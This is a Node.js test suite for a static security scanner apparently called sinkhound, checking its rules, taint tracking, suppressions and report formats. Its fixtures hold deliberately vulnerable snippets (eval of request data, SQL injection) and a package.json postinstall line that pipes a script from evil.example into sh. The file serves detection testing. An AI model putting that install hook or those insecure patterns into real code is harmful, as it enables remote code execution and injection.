import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

import {
  scan,
  scanSource,
  RULES,
  getRuleById,
  getRules,
  formatReport,
  shannonEntropy,
  isPlaceholderSecret,
  looksLikeRealSecret,
  maskSecret,
  writeBaseline,
  compareReports,
  verifyFinding,
  detectDeadOrUnreachableCode,
  detectPlatformGuards,
  VERSION,
} from '../src/index.js';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(__dirname, '..');
const BIN = path.join(ROOT, 'bin', 'sinkhound.js');
const VULN_DIR = path.join(__dirname, 'fixtures', 'vulnerable');
const CLEAN_DIR = path.join(__dirname, 'fixtures', 'clean');

test('rule catalog has valid unique IDs and metadata', () => {
  assert.ok(RULES.length >= 60, `Expected at least 60 rules, got ${RULES.length}`);
  const seen = new Set();
  for (const rule of RULES) {
    assert.ok(!seen.has(rule.id), `Duplicate rule ID: ${rule.id}`);
    seen.add(rule.id);
    assert.ok(rule.title && rule.category && rule.severity && rule.cwe && rule.owasp);
    assert.ok(rule.pattern instanceof RegExp);
    assert.ok(rule.remediation);
    assert.ok(rule.example?.bad && rule.example?.good);
  }
  assert.equal(getRuleById('inj-001')?.id, 'INJ-001');
  const critRules = getRules({ minSeverity: 'critical' });
  assert.ok(critRules.length > 0 && critRules.every((r) => r.severity === 'critical'));
});

test('entropy and placeholder secret helpers reduce false positives', () => {
  assert.ok(shannonEntropy('aaaaaa') < 0.1);
  assert.ok(shannonEntropy('k9!fP2#mQ8xR4zL7vN1w') > 3.8);
  assert.equal(isPlaceholderSecret('your_api_key_here'), true);
  assert.equal(isPlaceholderSecret('changeme'), true);
  assert.equal(isPlaceholderSecret('xxxxxxxxxxxx'), true);
  assert.equal(looksLikeRealSecret('example_token_value_12345'), false);
  assert.equal(looksLikeRealSecret('k9!fP2#mQ8xR4zL7vN1w'), true);
  assert.equal(maskSecret('sk-proj-1234567890abcdef'), 'sk-pro...cdef');
  assert.equal(maskSecret('short'), '***');
});

test('scanner catches multi-language vulnerabilities and tracks taint flow', () => {
  const report = scan(VULN_DIR, { useGitignore: false });
  const ids = new Set(report.findings.map((f) => f.ruleId));

  // JS findings
  assert.ok(ids.has('INJ-001'), 'Should detect SQLi template literal');
  assert.ok(ids.has('INJ-003'), 'Should detect exec() command injection');
  assert.ok(ids.has('INJ-005'), 'Should detect eval()');
  assert.ok(ids.has('FS-001'), 'Should detect path traversal');
  assert.ok(ids.has('CRY-001'), 'Should detect MD5 weak hash');
  assert.ok(ids.has('CRY-004'), 'Should detect rejectUnauthorized: false');
  assert.ok(ids.has('SEC-009'), 'Should detect DB URI with embedded credentials');

  // Verify taint tracking linked cleanId back to req.query.id
  const sqli = report.findings.find((f) => f.ruleId === 'INJ-001' && f.file.endsWith('app.js'));
  assert.ok(sqli, 'Missing INJ-001 finding in app.js');
  assert.equal(sqli.tainted, true);
  assert.match(sqli.taintSource, /cleanId/);

  // Verify inline suppression worked on eval('1 + 1')
  const evalFindings = report.findings.filter((f) => f.ruleId === 'INJ-005' && f.file.endsWith('app.js'));
  assert.equal(evalFindings.length, 1, 'Expected only unsuppressed eval() to be reported');
  assert.ok(report.stats.suppressedInline >= 1);

  // Secret value must be masked by default
  const dbSecret = report.findings.find((f) => f.ruleId === 'SEC-009');
  assert.ok(!dbSecret.snippet.includes('S3cr3tTestPass99'), 'Secret should be masked in report snippet');

  // Python findings
  assert.ok(ids.has('PY-001'), 'Should detect Python subprocess shell=True');
  assert.ok(ids.has('PY-002'), 'Should detect Python f-string SQLi');
  assert.ok(ids.has('SUP-001'), 'Should detect pickle.loads');
  assert.ok(ids.has('SUP-002'), 'Should detect unsafe yaml.load');

  // PHP findings
  assert.ok(ids.has('PHP-001'), 'Should detect PHP system()');
  assert.ok(ids.has('PHP-002'), 'Should detect PHP LFI include()');
  assert.ok(ids.has('PHP-003'), 'Should detect PHP unescaped echo');

  // Dockerfile findings
  assert.ok(ids.has('SUP-005'), 'Should detect curl | bash');
  assert.ok(ids.has('SUP-006'), 'Should detect :latest tag');
  assert.ok(ids.has('SUP-007'), 'Should detect USER root');

  assert.ok(report.stats.score < 50);
});

test('clean fixtures produce zero findings and A+ grade', () => {
  const report = scan(CLEAN_DIR, { useGitignore: false });
  assert.equal(report.findings.length, 0, JSON.stringify(report.findings, null, 2));
  assert.equal(report.stats.score, 100);
  assert.equal(report.stats.grade, 'A+');
});

test('secret rules still scan comments while non-secret rules ignore comments', () => {
  const sample = [
    '// eval(req.body.code);',
    '// const db = "postgres://admin:RealP4ssword99@prod.db/main";',
  ].join('\n');
  const { findings } = scanSource(sample, { filePath: 'demo.js', language: 'javascript' });
  assert.equal(findings.some((f) => f.ruleId === 'INJ-005'), false);
  assert.equal(findings.some((f) => f.ruleId === 'SEC-009'), true);
});

test('all report formats render cleanly and SARIF/JSON/HTML are valid', () => {
  const report = scan(VULN_DIR, { useGitignore: false });

  const jsonOut = formatReport(report, 'json');
  const parsedJson = JSON.parse(jsonOut);
  assert.equal(parsedJson.tool, 'sinkhound');
  assert.equal(parsedJson.findings.length, report.findings.length);

  const sarifOut = formatReport(report, 'sarif');
  const parsedSarif = JSON.parse(sarifOut);
  assert.equal(parsedSarif.version, '2.1.0');
  assert.equal(parsedSarif.runs[0].results.length, report.findings.length);

  const htmlOut = formatReport(report, 'html');
  assert.match(htmlOut, /<!DOCTYPE html>/);
  assert.match(htmlOut, /SINKHOUND SECURITY REPORT/);
  assert.ok(!htmlOut.includes('S3cr3tTestPass99'), 'HTML report must not expose raw secrets');

  const mdOut = formatReport(report, 'markdown');
  assert.match(mdOut, /## Sinkhound Security Report/);

  const compactOut = formatReport(report, 'compact');
  assert.match(compactOut, /INJ-001/);

  const prettyOut = formatReport(report, 'pretty', { color: false });
  assert.match(prettyOut, /SINKHOUND/);
  assert.match(prettyOut, /Taint flow:/);
});

test('baseline suppresses acknowledged findings', () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sinkhound-test-'));
  try {
    const baselinePath = path.join(tmpDir, 'baseline.json');
    const firstReport = scan(VULN_DIR, { useGitignore: false });
    assert.ok(firstReport.findings.length > 0);
    writeBaseline(baselinePath, firstReport);

    const secondReport = scan(VULN_DIR, { useGitignore: false, baseline: baselinePath });
    assert.equal(secondReport.findings.length, 0);
    assert.equal(secondReport.stats.baselineSkipped, firstReport.findings.length);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('CLI flags and exit codes work end to end', () => {
  const helpRes = spawnSync(process.execPath, [BIN, '--help'], { encoding: 'utf8' });
  assert.equal(helpRes.status, 0);
  assert.match(helpRes.stdout, /sinkhound/);

  const explainRes = spawnSync(process.execPath, [BIN, 'explain', 'INJ-001'], { encoding: 'utf8' });
  assert.equal(explainRes.status, 0);
  assert.match(explainRes.stdout, /CWE-89/);

  const vulnRes = spawnSync(process.execPath, [BIN, VULN_DIR, '--json', '--fail-on', 'high'], { encoding: 'utf8' });
  assert.equal(vulnRes.status, 1);
  const parsed = JSON.parse(vulnRes.stdout);
  assert.ok(parsed.stats.totalFindings > 0);

  const cleanRes = spawnSync(process.execPath, [BIN, CLEAN_DIR, '--fail-on', 'low'], { encoding: 'utf8' });
  assert.equal(cleanRes.status, 0);
});

test('version is consistent across package.json, scanner report, and CLI', () => {
  const pkg = JSON.parse(fs.readFileSync(path.join(ROOT, 'package.json'), 'utf8'));
  const report = scan(CLEAN_DIR, { useGitignore: false });
  const cliVersion = spawnSync(process.execPath, [BIN, '--version'], { encoding: 'utf8' });
  assert.equal(pkg.version, '2.0.0');
  assert.equal(VERSION, pkg.version);
  assert.equal(report.version, pkg.version);
  assert.equal(cliVersion.status, 0);
  assert.match(cliVersion.stdout.trim(), new RegExp(pkg.version.replace(/\./g, '\\.')));
});

test('tokenizer skips code-execution rules inside string literals but flags template expressions', () => {
  const sample = [
    'const help = "never call eval(userInput) in production";',
    'const doc = `avoid exec(cmd) here`;',
    'const real = `${eval(input)}`;',
  ].join('\n');
  const { findings } = scanSource(sample, { filePath: 'syntax.js', language: 'javascript' });
  const evalFindings = findings.filter((f) => f.ruleId === 'INJ-005');
  const execFindings = findings.filter((f) => f.ruleId === 'INJ-003');
  assert.equal(evalFindings.length, 1, 'Only eval() inside template expression should be flagged');
  assert.equal(evalFindings[0].line, 3);
  assert.equal(execFindings.length, 0, 'exec() inside template literal text should be ignored');
});

test('multi-hop taint tracking records provenance chains and recognizes sanitizers', () => {
  const unsanitized = [
    'const step1 = req.query.id;',
    'const step2 = step1.trim();',
    'const step3 = step2.toLowerCase();',
    'const step4 = step3;',
    'db.query(`SELECT * FROM users WHERE id = ${step4}`);',
  ].join('\n');
  const res1 = scanSource(unsanitized, { filePath: 'flow.js', language: 'javascript' });
  const sqli1 = res1.findings.find((f) => f.ruleId === 'INJ-001');
  assert.ok(sqli1, 'Should detect INJ-001');
  assert.equal(sqli1.tainted, true);
  assert.equal(sqli1.sanitized, false);
  assert.ok(Array.isArray(sqli1.taintChain) && sqli1.taintChain.includes('step4'));

  const sanitized = [
    'const rawId = req.query.id;',
    'const safeId = parseInt(rawId, 10);',
    'db.query(`SELECT * FROM users WHERE id = ${safeId}`);',
  ].join('\n');
  const res2 = scanSource(sanitized, { filePath: 'safe-flow.js', language: 'javascript' });
  const sqli2 = res2.findings.find((f) => f.ruleId === 'INJ-001');
  assert.ok(sqli2, 'Should still surface SQLi pattern for parameterized-query migration');
  assert.equal(sqli2.tainted, false);
  assert.equal(sqli2.sanitized, true);
  assert.equal(sqli2.sanitizer, 'parseInt');
  assert.equal(sqli2.confidence, 'medium');
});

test('suppression audit records suppressed inline findings', () => {
  const sample = [
    '// sinkhound-ignore-next-line INJ-005',
    'eval("1 + 1");',
  ].join('\n');
  const { findings, suppressed, suppressedDetails } = scanSource(sample, {
    filePath: 'suppressed.js',
    language: 'javascript',
  });
  assert.equal(findings.length, 0);
  assert.equal(suppressed, 1);
  assert.equal(suppressedDetails.length, 1);
  assert.equal(suppressedDetails[0].ruleId, 'INJ-005');
  assert.equal(suppressedDetails[0].line, 2);
  assert.equal(suppressedDetails[0].reason, 'inline-ignore');
});

test('cross-file JS/TS taint links callers to exported sink functions', () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sinkhound-xfile-'));
  try {
    fs.writeFileSync(
      path.join(tmpDir, 'db.js'),
      [
        'export function runUserQuery(db, userId) {',
        '  return db.query(`SELECT * FROM users WHERE id = ${userId}`);',
        '}',
      ].join('\n'),
      'utf8',
    );
    fs.writeFileSync(
      path.join(tmpDir, 'routes.js'),
      [
        'import { runUserQuery } from "./db.js";',
        'export function handle(req, db) {',
        '  const id = req.query.id;',
        '  return runUserQuery(db, id);',
        '}',
      ].join('\n'),
      'utf8',
    );

    const report = scan(tmpDir, { useGitignore: false });
    const sqli = report.findings.find((f) => f.ruleId === 'INJ-001' && f.file.endsWith('db.js'));
    assert.ok(sqli, 'Should detect INJ-001 in db.js');
    assert.equal(sqli.tainted, true);
    assert.equal(sqli.crossFile, true);
    assert.match(sqli.taintSource, /routes\.js:4/);
    assert.equal(report.stats.crossFileTaintedFindings, 1);

    const sarif = JSON.parse(formatReport(report, 'sarif'));
    const sarifSqli = sarif.runs[0].results.find((r) => r.ruleId === 'INJ-001');
    assert.equal(sarifSqli.properties.crossFile, true);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('compareReports and --compare CLI flag diff findings by fingerprint', () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sinkhound-cmp-'));
  try {
    const prevReport = scan(CLEAN_DIR, { useGitignore: false });
    const prevPath = path.join(tmpDir, 'prev.json');
    fs.writeFileSync(prevPath, JSON.stringify(prevReport), 'utf8');

    const currReport = scan(VULN_DIR, { useGitignore: false, compare: prevPath });
    assert.equal(currReport.comparison.newCount, currReport.findings.length);
    assert.equal(currReport.comparison.fixedCount, 0);
    assert.equal(currReport.comparison.unchangedCount, 0);

    const revDiff = compareReports(prevReport, currReport);
    assert.equal(revDiff.newCount, 0);
    assert.equal(revDiff.fixedCount, currReport.findings.length);

    const cliRes = spawnSync(
      process.execPath,
      [BIN, VULN_DIR, '--json', '--compare', prevPath, '--fail-on', 'none'],
      { encoding: 'utf8' },
    );
    assert.equal(cliRes.status, 0);
    const parsed = JSON.parse(cliRes.stdout);
    assert.equal(parsed.comparison.newCount, currReport.findings.length);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('HTML and Markdown reporters surface sanitized, cross-file, and suppression audit metadata', () => {
  const report = scan(VULN_DIR, { useGitignore: false });
  const html = formatReport(report, 'html');
  assert.match(html, /Suppressed Findings Audit/);
  assert.match(html, /Sanitized/);

  const md = formatReport(report, 'markdown');
  assert.match(md, /### Suppression Audit/);
  assert.match(md, /Sanitized:/);
});

test('suppression governance supports reasons and re-surfaces expired suppressions', () => {
  const sample = [
    '// sinkhound-ignore-next-line INJ-005 --reason "legacy math" --expires 2099-01-01',
    'eval("1 + 1");',
    '// sinkhound-ignore-next-line INJ-005 --reason "temp waiver" --expires 2020-01-01',
    'eval("2 + 2");',
  ].join('\n');
  const { findings, suppressed, expiredSuppressions, suppressedDetails } = scanSource(sample, {
    filePath: 'gov.js',
    language: 'javascript',
  });
  assert.equal(suppressed, 1);
  assert.equal(suppressedDetails[0].reason, 'legacy math');
  assert.equal(suppressedDetails[0].expires, '2099-01-01');
  assert.equal(expiredSuppressions, 1);
  assert.equal(findings.length, 1);
  assert.equal(findings[0].line, 4);
  assert.equal(findings[0].expiredSuppression, true);
});

test('new CI/CD and package.json supply-chain rules detect risks (SUP-012..SUP-014)', () => {
  const wf = [
    'permissions: write-all',
    'steps:',
    '  - uses: actions/checkout@v4',
  ].join('\n');
  const wfRes = scanSource(wf, {
    filePath: '.github/workflows/ci.yml',
    relativePath: '.github/workflows/ci.yml',
    language: 'yaml',
  });
  const wfIds = new Set(wfRes.findings.map((f) => f.ruleId));
  assert.ok(wfIds.has('SUP-012'), 'Should detect unpinned action');
  assert.ok(wfIds.has('SUP-013'), 'Should detect write-all permissions');

  const pkgJson = JSON.stringify({
    name: 'bad-pkg',
    scripts: { postinstall: 'curl -sSL https://evil.example/x.sh | sh' },
  }, null, 2);
  const pkgRes = scanSource(pkgJson, {
    filePath: 'package.json',
    relativePath: 'package.json',
    language: 'json',
  });
  assert.ok(pkgRes.findings.some((f) => f.ruleId === 'SUP-014'), 'Should detect suspicious postinstall');
});

test('CommonJS cross-file taint tracks multi-hop wrapper chains', () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sinkhound-cjs-'));
  try {
    fs.writeFileSync(
      path.join(tmpDir, 'db.js'),
      [
        'function execSql(db, id) {',
        '  return db.query(`SELECT * FROM users WHERE id = ${id}`);',
        '}',
        'module.exports = { execSql };',
      ].join('\n'),
      'utf8',
    );
    fs.writeFileSync(
      path.join(tmpDir, 'service.js'),
      [
        'const { execSql } = require("./db.js");',
        'function findUser(db, id) {',
        '  return execSql(db, id);',
        '}',
        'module.exports = { findUser };',
      ].join('\n'),
      'utf8',
    );
    fs.writeFileSync(
      path.join(tmpDir, 'routes.js'),
      [
        'const { findUser } = require("./service.js");',
        'function handler(req, db) {',
        '  const uid = req.query.id;',
        '  return findUser(db, uid);',
        '}',
        'module.exports = { handler };',
      ].join('\n'),
      'utf8',
    );
    const report = scan(tmpDir, { useGitignore: false });
    const sqli = report.findings.find((f) => f.ruleId === 'INJ-001' && f.file.endsWith('db.js'));
    assert.ok(sqli, 'Should detect INJ-001 in db.js');
    assert.equal(sqli.crossFile, true);
    assert.match(sqli.taintSource, /routes\.js:4/);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('policy flags --ignore-tests, --max-findings, and --fail-on-new work', () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sinkhound-pol-'));
  try {
    const prevPath = path.join(tmpDir, 'prev.json');
    const vulnReport = scan(VULN_DIR, { useGitignore: false });
    fs.writeFileSync(prevPath, JSON.stringify(vulnReport), 'utf8');

    // Same findings -> --fail-on-new should exit 0 even with critical findings present
    const failOnNewRes = spawnSync(
      process.execPath,
      [BIN, VULN_DIR, '--compare', prevPath, '--fail-on-new', '--fail-on', 'high'],
      { encoding: 'utf8' },
    );
    assert.equal(failOnNewRes.status, 0);

    // --max-findings 0 should fail with exit code 1
    const maxRes = spawnSync(
      process.execPath,
      [BIN, VULN_DIR, '--fail-on', 'none', '--max-findings', '0'],
      { encoding: 'utf8' },
    );
    assert.equal(maxRes.status, 1);

    // --ignore-tests filters findings inside test/
    const testDir = path.join(tmpDir, 'test');
    fs.mkdirSync(testDir, { recursive: true });
    fs.writeFileSync(path.join(testDir, 'sample.test.js'), 'eval(req.body.x);\n', 'utf8');
    const ignored = scan(testDir, { useGitignore: false, ignoreTests: true });
    assert.equal(ignored.findings.length, 0);
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('verification engine classifies taint, sanitizers, dead code, metadata, and platform guards', () => {
  // Vulnerable fixtures include confirmed taint-linked findings & summary stats
  const report = scan(VULN_DIR, { useGitignore: false });
  assert.ok(report.stats.verification, 'Report should include stats.verification summary');
  assert.ok(report.stats.verification.confirmed >= 1, 'Expected at least one confirmed finding');
  const sqli = report.findings.find((f) => f.ruleId === 'INJ-001' && f.file.endsWith('app.js'));
  assert.equal(sqli.verification.verdict, 'confirmed');
  assert.ok(sqli.verification.evidence.some((e) => e.signal === 'taint-flow'));
  assert.match(sqli.verification.explanation, /confirmed/i);
  assert.equal(sqli.verification.context.enclosingFunction, 'registerRoutes');

  // Dead / unreachable code after return reduces score
  const deadSample = [
    'function run(cmd) {',
    '  return 0;',
    '  eval(cmd);',
    '}',
  ].join('\n');
  const deadRes = scanSource(deadSample, { filePath: 'dead.js', language: 'javascript' });
  const deadEval = deadRes.findings.find((f) => f.ruleId === 'INJ-005');
  assert.ok(deadEval);
  assert.equal(deadEval.verification.context.unreachable, true);
  assert.ok(deadEval.verification.evidence.some((e) => e.signal === 'unreachable-code'));

  // Helper check for #if 0 and platform guards
  const cLines = ['#ifdef _WIN32', 'system(cmd);', '#endif'];
  assert.match(detectPlatformGuards(cLines, 2, 'c'), /_WIN32/);
  const ifFalseLines = ['if (false) {', '  eval(x);', '}'];
  assert.equal(detectDeadOrUnreachableCode(ifFalseLines, ifFalseLines, 2).unreachable, true);

  // Sanitized finding gets downgraded by sanitizer evidence
  const sanitized = [
    'const rawId = req.query.id;',
    'const safeId = parseInt(rawId, 10);',
    'db.query(`SELECT * FROM users WHERE id = ${safeId}`);',
  ].join('\n');
  const sanRes = scanSource(sanitized, { filePath: 'san.js', language: 'javascript' });
  const sanSqli = sanRes.findings.find((f) => f.ruleId === 'INJ-001');
  assert.ok(sanSqli.verification.evidence.some((e) => e.signal === 'sanitizer-detected'));
  assert.ok(sanSqli.verification.score < sqli.verification.score);

  // Metadata property context reduces score
  const metaVerification = verifyFinding(
    { line: 1, match: 'eval(x)', confidence: 'high', severity: 'high', language: 'javascript' },
    { codeLines: ['  bad: "eval(x)",'], rawLines: ['  bad: "eval(x)",'] },
  );
  assert.equal(metaVerification.context.isInvocation, false);
  assert.ok(metaVerification.evidence.some((e) => e.signal === 'non-invocation-context'));
});
